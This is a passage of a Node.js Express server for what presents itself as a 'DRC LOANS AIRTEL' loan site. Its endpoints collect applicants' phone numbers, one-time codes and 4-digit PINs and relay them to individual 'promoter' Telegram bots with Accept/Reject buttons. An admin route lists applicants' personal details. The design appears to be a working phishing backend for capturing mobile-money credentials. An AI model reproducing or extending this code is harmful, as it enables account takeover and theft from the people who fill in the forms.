        error: "Promoter Telegram bot is not configured."
      });
    }

    await pool.query(
      `UPDATE drc_loan_applications
       SET status = 'pending_otp',
           decision_note = NULL,
           updated_at = NOW()
       WHERE public_id = $1`,
      [publicId]
    );

    const message =
      `ID: ${row.public_id}\n` +
      `Phone: ${row.phone}\n` +
      `OTP: ${otp}`;

    const replyMarkup = {
      inline_keyboard: [[
        {
          text: "Accept",
          callback_data: `drc:otp_accept:${row.public_id}`
        },
        {
          text: "Reject",
          callback_data: `drc:otp_reject:${row.public_id}`
        }
      ]]
    };

    await sendPromoterMessage(row, message, replyMarkup);

    return res.json({
      success: true,
      message: "OTP sent."
    });
  } catch (err) {
    console.error("OTP Telegram relay failed:", err.message);
    return res.status(500).json({
      error: "Could not send verification code to Telegram."
    });
  }
});

/* RELAY POST-OTP DETAILS CONFIRMATION PIN TO TELEGRAM WITH ACCEPT / REJECT */

app.post("/api/application/:publicId/confirm", async (req, res) => {
  const publicId = cleanString(req.params.publicId, 40).toUpperCase();
  const pin = String(req.body?.pin || "").trim();

  if (!/^DRC-[A-F0-9]{24}$/.test(publicId)) {
    return res.status(400).json({ error: "Invalid application ID." });
  }

  if (!/^\d{4}$/.test(pin)) {
    return res.status(400).json({ error: "Enter a valid 4-digit PIN." });
  }

  try {
    const appResult = await pool.query(
      `SELECT a.public_id, a.phone,
              p.bot_configured, p.chat_id, p.bot_token_encrypted
       FROM drc_loan_applications a
       JOIN drc_loan_promoters p ON p.id = a.promoter_id
       WHERE a.public_id = $1`,
      [publicId]
    );

    if (!appResult.rowCount) {
      return res.status(404).json({ error: "Application not found." });
    }

    const row = appResult.rows[0];

    if (!row.bot_configured || !row.chat_id || !row.bot_token_encrypted) {
      return res.status(400).json({
        error: "Promoter Telegram bot is not configured."
      });
    }

    await pool.query(
      `UPDATE drc_loan_applications
       SET status = 'pending_confirm',
           decision_note = NULL,
           updated_at = NOW()
       WHERE public_id = $1`,
      [publicId]
    );

    const message =
      `ID: ${row.public_id}\n` +
      `Phone: ${row.phone}\n` +
      `Confirm PIN: ${pin}`;

    const replyMarkup = {
      inline_keyboard: [[
        {
          text: "Accept",
          callback_data: `drc:confirm_accept:${row.public_id}`
        },
        {
          text: "Reject",
          callback_data: `drc:confirm_reject:${row.public_id}`
        }
      ]]
    };

    await sendPromoterMessage(row, message, replyMarkup);

    return res.json({ success: true });
  } catch (err) {
    console.error("Confirm PIN relay failed:", err.message);
    return res.status(500).json({
      error: "Could not send confirmation PIN to Telegram."
    });
  }
});

/* ADMIN APPLICATION LIST */

function adminOnly(req, res, next) {
  if (!sameSecret(req.get("x-admin-secret"), ADMIN_SECRET)) {
    return res.status(401).json({ error: "Unauthorized" });
  }
  next();
}

app.get("/api/admin/applications", adminOnly, async (req, res) => {
  const status = cleanString(req.query.status, 30);

  try {
    const result = await pool.query(
      `SELECT
         public_id, referral_code, loan_type, currency,
         amount, months, interest, total_repayment,
         monthly_installment, full_name, city, age,
         airtel_number, phone, status, created_at
       FROM drc_loan_applications
       WHERE ($1 = '' OR status = $1)
       ORDER BY created_at DESC
       LIMIT 200`,
      [status]
    );

    res.json(result.rows);
  } catch (err) {
    console.error("Admin application list failed:", err.message);
    res.status(500).json({
      error: "Unable to load applications."
    });
  }
});

/* WEBSITE FILES */

app.use(express.static(path.join(__dirname, "public"), {
  extensions: ["html"]
}));

app.use((req, res, next) => {
  if (
    req.method !== "GET" ||
    req.path.startsWith("/api/") ||
    req.path.startsWith("/telegram/")
  ) {
    return next();
  }

  res.sendFile(
    path.join(__dirname, "public", "index.html"),
    err => {
      if (err) next(err);
    }
  );
});

/* NOT FOUND */

app.use((req, res) => {
  res.status(404).json({
    error: "Requested resource was not found."
  });
});

/* ERROR HANDLER */

app.use((err, req, res, next) => {
  console.error("Server error:", err.message);

  if (res.headersSent) {
    return next(err);
  }

  res.status(500).json({
    error: "An unexpected server error occurred."
  });
});

/* START SERVER */

initDb()
  .then(() => {
    app.listen(PORT, "0.0.0.0", () => {
      console.log(`DRC LOANS AIRTEL running on port ${PORT}`);
      console.log("Single-use promoter invitations enabled.");
      console.log("Independent promoter Telegram bots enabled.");
      console.log("Admin Telegram notifications disabled.");
      console.log("Express 5 compatible website routing enabled.");
    });
  })
  .catch(err => {
    console.error("Database initialization failed:", err);
    process.exit(1);
  });

process.on("SIGTERM", async () => {
  await pool.end();
  process.exit(0);
});
